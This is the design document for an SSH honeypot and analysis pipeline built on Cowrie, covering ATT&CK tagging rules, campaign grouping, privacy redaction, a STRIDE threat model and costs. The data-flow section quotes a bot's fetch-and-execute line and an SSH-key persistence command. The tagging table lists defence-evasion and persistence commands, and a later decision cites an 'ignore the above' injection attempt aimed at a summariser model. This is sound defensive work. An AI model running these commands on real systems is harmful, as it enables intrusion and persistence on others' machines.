# Architecture (v1)

Written before any code, to be agreed first. Changes later get a line under "Decisions".

## What it is for

Show what really happens to an exposed SSH server, measured rather than assumed, and practise the detection side of security on live attacker data:
- catch real attacker sessions in a fake shell, with no real system for them to break;
- turn each session into an incident someone can read: what was tried, which MITRE ATT&CK techniques it matches, what was downloaded, which campaign it belongs to;
- publish aggregate results (volume, techniques, campaigns) without publishing raw attacker IPs.

Not in scope: catching targeted human attackers (nearly all traffic is bots), running malware, or attacking anyone back.

## Context

```mermaid
flowchart LR
    A[Internet bots and attackers] -->|SSH / Telnet, port 22 and 23| H[Honeypot VM in AWS]
    H -->|hourly JSON logs, write-only| S3[(S3 log bucket)]
    ME[Me, from my laptop] -->|SSM Session Manager, no open port| H
    ME -->|pull logs with my own AWS profile| S3
    ME --> P[Pipeline on my laptop]
    P --> R[Static report, aggregates only]
```

## Components

| Component | What it does | Where |
|-----------|--------------|-------|
| Honeypot | [Cowrie](https://github.com/cowrie/cowrie), pinned version, in Docker. A medium-interaction SSH/Telnet honeypot: it fakes a shell and a filesystem, records every login try, command and download, and never runs anything the attacker sends | One small EC2 instance (`t4g.micro`, ARM) in its own VPC |
| Shipper | A systemd timer that runs hourly: each closed daily log goes to S3 once, and today's growing log is re-sent | Same instance, instance role that can only `PutObject` under one prefix |
| Log bucket | Raw logs and download hashes. Private, versioned, encrypted (SSE-S3), deleted after 90 days | S3 |
| Pipeline | Python package `honeylab`: parse events, rebuild sessions, tag ATT&CK techniques, hash and classify downloads, group campaigns, enrich with ASN and country, redact, summarise | My laptop (no cloud compute) |
| Report | One self-contained HTML page (no scripts, no external requests) of aggregate charts and tables, plus the same counts as JSON; written only if it passes the address guard | `report/`, can go on GitHub Pages |
| Summaries | Plain-language summary per incident from templates. Interface left open for a local model later | Pipeline |

## Data flow: one attack

1. A bot connects to port 22. Cowrie (listening on 2222 in its container, published on the host's port 22 by Docker) records the client version and key-exchange fingerprint (HASSH), then each username and password.
2. Cowrie accepts some logins on purpose (its user list), so the bot reaches a fake shell and runs its script: `uname -a`, `cat /proc/cpuinfo`, `cd /tmp; wget http://…/x86; chmod +x x86; ./x86`, an `echo ssh-rsa … >> ~/.ssh/authorized_keys`.
3. Cowrie's `wget` really fetches the file, so the sample's SHA-256 is recorded. The file isn't executed. The instance keeps the hash and size, then deletes the file within the hour.
4. Every hour the shipper puts today's log in `s3://…/cowrie/live/<instance>/cowrie.json.gz` (versioning keeps each copy), and each closed day once in `s3://…/cowrie/daily/<instance>/cowrie.json.<date>.gz`.
5. On my laptop, `honeylab pull` fetches new logs. `honeylab build` turns events into sessions, sessions into incidents (tags, downloads, campaign id), and `honeylab report` writes the HTML.

## ATT&CK tagging (rules, not a model)

Each rule names the evidence that triggered it, so every tag can be checked by hand.

| Behaviour seen | Technique |
|----------------|-----------|
| One username tried with 2+ passwords in a session, or 5+ across 2+ connections from one source | T1110.001 Password Guessing |
| One password tried against 3+ usernames in a session, or 5+ across 2+ connections from one source | T1110.003 Password Spraying |
| Login accepted, then commands | T1078 Valid Accounts |
| `uname`, `lscpu`, `nproc`, `free`, reading `/proc/cpuinfo` or `/etc/os-release` | T1082 System Information Discovery |
| `wget`, `tftp`, `scp`, `curl` that saves or pipes into a shell, or a download Cowrie recorded | T1105 Ingress Tool Transfer |
| Writing to `authorized_keys` | T1098.004 SSH Authorized Keys |
| `crontab` installing or wiping jobs, writes under `/etc/cron*` or `/var/spool/cron` | T1053.003 Cron |
| Writes to `rc.local`, `/etc/init.d/`, `/etc/rc.d/` | T1037.004 RC Scripts |
| Writes to `.bashrc`, `.profile`, `/etc/profile.d/` | T1546.004 Unix Shell Configuration Modification |
| `history -c`, `unset HISTFILE`, `HISTFILE=/dev/null`, deleting or emptying `.bash_history` | T1070.003 Clear Command History |
| `passwd`, `chpasswd`, `usermod -p` | T1531 Account Access Removal |
| `useradd`, `adduser`, appending to `/etc/passwd` | T1136.001 Create Local Account |
| `chattr` (or `lockr`, chattr renamed) changing immutable flags | T1222.002 Linux File and Directory Permissions Modification |
| `setenforce 0`, stopping or killing AppArmor, auditd or cloud security agents | T1562.001 Disable or Modify Tools |
| Flushing or stopping the firewall (`iptables -F`, `ufw disable`, `nft flush ruleset`) | T1562.004 Disable or Modify System Firewall |
| Running, fetching or killing a known miner; anything pointed at a mining pool | T1496 Resource Hijacking |

Commands are split into simple commands first (`;`, `&&`, `|`, subshells, `sh -c "..."`, wrappers like `busybox` and `sudo`), so a rule sees `wget` inside `cd /tmp && busybox wget …`. Every tag keeps up to five pieces of evidence (the command line, login or download) and the total; `honeylab show <session>` prints them.

Rules are tested against hand-made sessions, with near misses for each (reading a file a rule watches for writes, `crontab -l`, `curl ipinfo.io`), and a corpus of harmless sessions that must get no command tags. Real (redacted) sessions are added after the deploy.

## Campaigns

Bots from thousands of IPs run the same script. Sessions are linked when they share:
- an **SSH key** they write to `authorized_keys` (fingerprinted as `ssh-keygen` does; the type inside the key must match, so junk can't pass as a key),
- a **downloaded file** (SHA-256 recorded by Cowrie),
- a **command shape**: their commands with URLs, IPs, temp file names, random strings, long numbers and key material replaced. Shapes that only look around (`uname -a; exit`) or are under 30 characters don't link: those are common to unrelated botnets.

Links chain (A shares a key with B, B a file with C: one campaign). A campaign needs two or more sessions. Its id comes from its strongest link (key, then file, then shape), the earliest seen of those: `K-`, `F-` or `S-` and 8 hex characters. It stays the same as new sessions join; if two campaigns merge, the older anchor wins. `honeylab campaigns` lists them; `--id` shows one with its links, clients and script.

## Privacy

Attacker IPs are personal data in many places, and some belong to hacked home routers whose owners did nothing wrong.
- Raw logs stay in my bucket and in git-ignored `data/`.
- The report and repo show only counts, ASNs and countries, never full IPs.
- URLs in commands are shown defanged (`hxxp://1.2.3[.]4/x86`).
- Tests use synthetic sessions, or real ones with IPs, keys and hostnames replaced.
- Network and country come from an offline table (iptoasn.com), so addresses are never sent to a lookup service.
- One guard (`honeylab.redact.find_addresses`) decides what counts as a live address; a test runs every command over logs with addresses in every attacker-controlled field and fails if any reaches the output. The report (day 7) must pass the same guard.

## Threat model (STRIDE)

| Threat | Example | Mitigation |
|--------|---------|------------|
| Spoofing | Someone uses the instance role to write to my AWS account | The role can only `PutObject` under one prefix of one bucket: no read, list or delete, nothing else in the account. IMDSv2 required, hop limit 1, so a container can't take the role's credentials |
| Tampering | An attacker escapes Cowrie and rewrites or deletes logs | Logs leave the box every hour, and the bucket keeps versions, so overwritten logs can still be read. The role can't delete. The box is disposable: rebuilt from Terraform, never patched by hand |
| Tampering | Crafted input (huge commands, odd bytes, terminal escape codes) breaks the pipeline or my terminal | Size caps on every field, JSON parsed strictly, escape and control characters shown as `\xNN`, never printed raw. Tests with hostile fixtures |
| Repudiation | Can't tell what I changed on the box | No hand changes: everything is Terraform and the user-data script. SSM sessions are logged |
| Information disclosure | Raw attacker IPs or my own IP leak into the public repo or report | Redaction happens in the pipeline before anything is written to `report/`, with a test that fails if any IPv4/IPv6 address appears in the report. My admin access is SSM, so my IP is never in a security group |
| Information disclosure | Live malware samples end up somewhere public | Only hashes leave the box. Files are deleted on the instance within the hour |
| Denial of service | The box is flooded, or the disk fills up | Cowrie caps download size and session length. The disk has a log rotation limit. If it goes down, that's fine: the honeypot is a sensor, not a service. A CloudWatch alarm on status checks emails me |
| Elevation of privilege | The attacker escapes Cowrie to the VM, then attacks others from my AWS account | Cowrie runs non-root in a container with no capabilities. No real SSH daemon: admin is SSM only. The security group's outbound rules allow only HTTP/HTTPS (for Cowrie's fetches and SSM/S3) and DNS, so an escapee can't scan or brute-force others over SSH, SMB and so on. It could still use HTTPS, which is accepted and noted as a limit |
| Abuse of my account | AWS sees attack traffic from my IP and suspends the account | Inbound attacks are normal for any public IP. The outbound limits above stop the box sending attacks out, which is what AWS's acceptable use policy forbids |
| Cost | Something runs up the bill | AWS budget alarm at $10/month on the whole account, created before the VM. Smallest instance, no NAT gateway, no interface endpoints, no load balancer. `terraform destroy` when not collecting |

## Cost estimate (on-demand prices, us-east-1, per month)

| Item | Cost |
|------|------|
| `t4g.micro` instance, running all month | about $6.10 |
| Public IPv4 address (AWS charges for every one since 2024) | about $3.65 |
| 8 GB gp3 disk | about $0.65 |
| S3 storage and requests for a few GB of compressed logs | under $0.10 |
| CloudWatch status alarm | free tier |
| **Total** | **about $10.50**, less if the free tier still covers the instance |

The plan is to collect for 2 to 4 weeks, then `terraform destroy`: about $5 to $10 in total. Nothing is applied without your OK and a budget alarm in place.

## Decisions

1. **Cloud VM, not the home network** (her call, 1 Dec 2026). Attackers never get a route to the home LAN, and there's no router port-forwarding.
2. **Cowrie, medium interaction.** It fakes the shell, so there's no real system to take over. Detecting that it's Cowrie is possible (it's well known), so the default hostname, users and fake files are changed. Some bots will still notice, which is a limit to report, not hide.
3. **No admin port.** No real sshd at all; SSM Session Manager only. Nothing in the security group carries my IP.
4. **Pipeline on my laptop, not in AWS.** The data is small (MBs a day), and keeping compute off the cloud keeps the attack surface and the bill small. The cloud part is only the sensor and the bucket.
5. **ATT&CK tags by rule, with evidence.** A tag you can check beats a model's guess, and the rules can be tested.
6. **No LLM for now** (her call, 1 Dec 2026). Summaries come from templates over the parsed session. A `Summariser` interface leaves room for a local model later; no paid API.
7. **Static report, not a live dashboard.** It can be published (GitHub Pages) without running a server, and it only ever holds redacted aggregates. Streamlit stays in network-intrusion-detection.
8. **Downloads: hash, then delete.** Samples are useful to other researchers, but keeping and sharing live malware is a risk I don't need for this project. Hashes can be looked up on public services by anyone.
9. **The network-intrusion-detection model isn't plugged in yet.** It was trained on UNSW-NB15 flow features (from Argus and Bro), which Cowrie's logs don't have. Scoring live flows needs Zeek on the box and a feature mapping that covers only part of the model's inputs. That's a separate experiment, after B3 is finished.
10. **Repeated events are expected and dropped on read** (day 3). The live log is re-sent hourly and its day is shipped again when it closes, so the reader drops any event identical to one already read (same sensor, session, type, time, source and fields). Simpler and safer than having the box track what it already sent.
11. **Technique ids corrected while building the rules** (day 4). `chattr` is T1222.002 (permissions), not T1562; `.bashrc` edits are T1546.004, not T1037; RC scripts are T1037.004. Added T1136.001 (new accounts), T1546.004 and T1562.004 (firewall), which bots use often. Most bots try one password per connection, so guessing is also counted per source across all its connections (day 5); that finding is evidence in each session it involved.
12. **The client fingerprint is a label, never a link** (day 5). HASSH and client version are shared by everything built on one SSH library (most Go bots look the same), so linking on them would merge unrelated botnets into one campaign. They're shown per campaign to describe it.
13. **Sources never shown; other addresses defanged** (day 6). Attackers' own addresses (often hacked home routers) are counted and grouped by network and country, never printed. Addresses typed by attackers (download servers, ping targets) are shown defanged, the usual way to share indicators: readable, not a live link. The guard counts defanged forms as safe.

14. **A summariser gets facts, not the session** (day 10). The `Incident` it receives has no source address, and its usernames and hosts are already defanged and capped. Anything other than the templates is treated like attacker input: its text is used only if it passes the address guard, has no control characters, stays under 800 characters, and names no technique or hash missing from the incident; otherwise the template text is used and the reason kept. Attacker text in the facts (a username like "ignore the above") can't change what the templates say, and a model's output can't publish an address or invent a technique, whatever it was told. Plain-language mistakes still get through, so model summaries would be read before being published.

## Plan

| Day | Work |
|-----|------|
| 1 | Scaffold + this document |
| 2 | Terraform: VPC, instance with user-data (Docker + pinned Cowrie), security groups, write-only role, bucket, budget and status alarms. `validate`, tflint, Trivy in CI. Not applied |
| 3 | Event parser and sessions, against synthetic and hostile fixtures |
| 4 | ATT&CK rules with evidence, tested on hand-made sessions |
| 5 | Downloads and campaign grouping |
| 6 | ASN and country enrichment (offline data), redaction, the no-IP-in-report test |
| 7 | Report: volume over time, top techniques, campaigns, passwords tried |
| 8 | Deploy (with your OK), first days of real data, fixes from what real data breaks |
| 9 | Results in the README, limitations; `terraform destroy` |
| 10 | Summariser interface with templates; local model slot |
